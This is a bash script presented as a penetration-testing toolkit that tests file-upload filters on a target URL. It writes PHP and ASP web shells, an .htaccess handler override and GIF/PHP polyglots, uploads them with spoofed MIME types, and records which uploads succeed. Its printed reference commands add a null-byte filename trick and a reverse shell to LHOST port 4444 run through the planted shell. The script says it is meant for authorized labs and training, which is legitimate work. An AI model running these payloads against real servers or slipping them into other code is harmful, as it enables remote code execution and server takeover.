#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - File Upload Bypass Tester
#
# Usage:
#   ./upload_tester.sh <UPLOAD_URL> [FILE_PARAM] [OUTPUT_DIR]
#
# Example:
#   ./upload_tester.sh "http://10.10.10.10/upload.php" "file" ./upload_out
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

UPLOAD_URL="${1:-}"
FILE_PARAM="${2:-file}"
OUT="${3:-/tmp/upload_$(date +%s)}"

if [[ -z "$UPLOAD_URL" ]]; then
    echo "Usage: $0 <UPLOAD_URL> [FILE_PARAM] [OUTPUT_DIR]"
    echo "  Example: $0 'http://10.10.10.10/upload.php' 'file' ./upload_out"
    exit 1
fi

mkdir -p "$OUT/payloads"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "============================================================"
echo "         FILE UPLOAD BYPASS TESTER"
echo "============================================================"
echo -e "${NC}"
echo "Upload URL : $UPLOAD_URL"
echo "File Param : $FILE_PARAM"
echo "Output     : $OUT"
echo

# ─────────────────────────────────────────────
# PHP Webshell payloads
# ─────────────────────────────────────────────
SHELL_CONTENT='<?php system($_GET["cmd"]); ?>'
SHELL_SHORT='<?=`$_GET[c]`?>'
MAGIC_GIF="GIF89a"

# ─────────────────────────────────────────────
# Payload files with different extensions
# ─────────────────────────────────────────────
info "Generating payload files..."

create_payload() {
    local fname="$1"; local content="$2"
    printf '%s' "$content" > "$OUT/payloads/$fname"
}

# PHP extension bypasses
create_payload "shell.php"     "$SHELL_CONTENT"
create_payload "shell.php3"    "$SHELL_CONTENT"
create_payload "shell.php4"    "$SHELL_CONTENT"
create_payload "shell.php5"    "$SHELL_CONTENT"
create_payload "shell.php7"    "$SHELL_CONTENT"
create_payload "shell.phtml"   "$SHELL_CONTENT"
create_payload "shell.pht"     "$SHELL_CONTENT"
create_payload "shell.PhP"     "$SHELL_CONTENT"
create_payload "shell.PHP"     "$SHELL_CONTENT"

# Double extension bypasses
create_payload "shell.php.jpg"  "$SHELL_CONTENT"
create_payload "shell.php.png"  "$SHELL_CONTENT"
create_payload "shell.jpg.php"  "$SHELL_CONTENT"

# .htaccess upload (makes .evil execute as PHP on Apache)
create_payload ".htaccess"  'AddType application/x-httpd-php .evil'
create_payload "shell.evil" "$SHELL_CONTENT"

# ASP/ASPX payloads
create_payload "shell.asp"  '<%eval request("cmd")%>'
create_payload "shell.asa"  '<%eval request("cmd")%>'
create_payload "shell.cer"  '<%eval request("cmd")%>'

# Polyglot: valid GIF header + PHP code
printf '%s\n%s' "$MAGIC_GIF" "$SHELL_CONTENT" > "$OUT/payloads/polyglot.php.gif"
printf '%s\n%s' "$MAGIC_GIF" "$SHELL_CONTENT" > "$OUT/payloads/polyglot.gif.php"

# Short tag variant
create_payload "shell_short.php"  "$SHELL_SHORT"

ok "Payload files created in: $OUT/payloads/"
echo

# ─────────────────────────────────────────────
# MIME types to try
# ─────────────────────────────────────────────
FAKE_MIMES=(
    "image/jpeg"
    "image/png"
    "image/gif"
    "application/octet-stream"
    "text/plain"
)

# ─────────────────────────────────────────────
# Upload Test Loop
# ─────────────────────────────────────────────

HITS_FILE="$OUT/upload_hits.txt"
echo "UPLOAD HITS - $(date)" > "$HITS_FILE"
HIT_COUNT=0
TESTED=0

info "Testing uploads with MIME type bypasses..."
echo

for PAYLOAD_FILE in "$OUT/payloads/"*; do
    [[ -f "$PAYLOAD_FILE" ]] || continue
    FNAME=$(basename "$PAYLOAD_FILE")

    for MIME in "${FAKE_MIMES[@]}"; do
        TESTED=$((TESTED + 1))

        RESPONSE=$(curl -sk \
            --max-time 8 \
            -F "${FILE_PARAM}=@${PAYLOAD_FILE};type=${MIME};filename=${FNAME}" \
            -w "\n###STATUS###%{http_code}" \
            "$UPLOAD_URL" 2>/dev/null)

        # The marker itself is made of '#' characters, so splitting on
        # '#' with cut -f4 lands on the literal word "STATUS", not the
        # status code that follows it. Use a lookbehind instead.
        HTTP_CODE=$(echo "$RESPONSE" | grep -oP '###STATUS###\K[0-9]+')
        BODY=$(echo "$RESPONSE" | grep -v "###STATUS###")

        if echo "$BODY" | grep -qiE 'success|uploaded|file saved|ok|stored|complete'; then
            HIT_COUNT=$((HIT_COUNT + 1))
            hit "UPLOAD SUCCESS: $FNAME (MIME: $MIME, HTTP: $HTTP_CODE)"
            {
                echo "FILE: $FNAME  |  MIME: $MIME  |  HTTP: $HTTP_CODE"
                echo "$BODY" | head -n 5
                echo
            } >> "$HITS_FILE"
        fi

        printf "\r[*] Tested %d | Hits: %d | Current: %-30s" "$TESTED" "$HIT_COUNT" "$FNAME"
    done
done

echo
echo

# ─────────────────────────────────────────────
# Manual Reference Commands
# ─────────────────────────────────────────────
echo -e "${CYAN}"
echo "============================================================"
echo "       MANUAL UPLOAD BYPASS COMMANDS"
echo "============================================================"
echo -e "${NC}"

echo -e "${GREEN}[1] Basic PHP upload with MIME spoof:${NC}"
echo "  curl -F '${FILE_PARAM}=@shell.php;type=image/jpeg' ${UPLOAD_URL}"
echo
echo -e "${GREEN}[2] .htaccess injection (Apache only):${NC}"
echo "  echo 'AddType application/x-httpd-php .jpg' > .htaccess"
echo "  curl -F '${FILE_PARAM}=@.htaccess;type=image/jpeg' ${UPLOAD_URL}"
echo "  # Then upload shell.jpg with PHP content"
echo
echo -e "${GREEN}[3] Polyglot GIF + PHP:${NC}"
echo "  printf 'GIF89a\n<?php system(\$_GET[\"cmd\"]); ?>' > poly.php.gif"
echo "  curl -F '${FILE_PARAM}=@poly.php.gif;type=image/gif' ${UPLOAD_URL}"
echo
echo -e "${GREEN}[4] Null byte (PHP < 5.3.4):${NC}"
echo "  curl -F '${FILE_PARAM}=@shell.php' -F 'filename=shell.php%00.jpg' ${UPLOAD_URL}"
echo
echo -e "${GREEN}[5] After finding upload path, execute:${NC}"
echo "  curl 'http://<TARGET>/uploads/shell.php?cmd=id'"
echo "  curl 'http://<TARGET>/uploads/shell.php?cmd=bash+-c+\"bash+-i+>%26+/dev/tcp/LHOST/4444+0>%261\"'"
echo

# Summary
{
    echo "============================================================"
    echo "UPLOAD TESTER SUMMARY"
    echo "============================================================"
    echo "Upload URL    : $UPLOAD_URL"
    echo "Total Tested  : $TESTED"
    echo "Successful    : $HIT_COUNT"
    echo "Output Dir    : $OUT"
    echo "============================================================"
} | tee "$OUT/UPLOAD_SUMMARY.txt"

ok "Payload files & results saved to: $OUT"
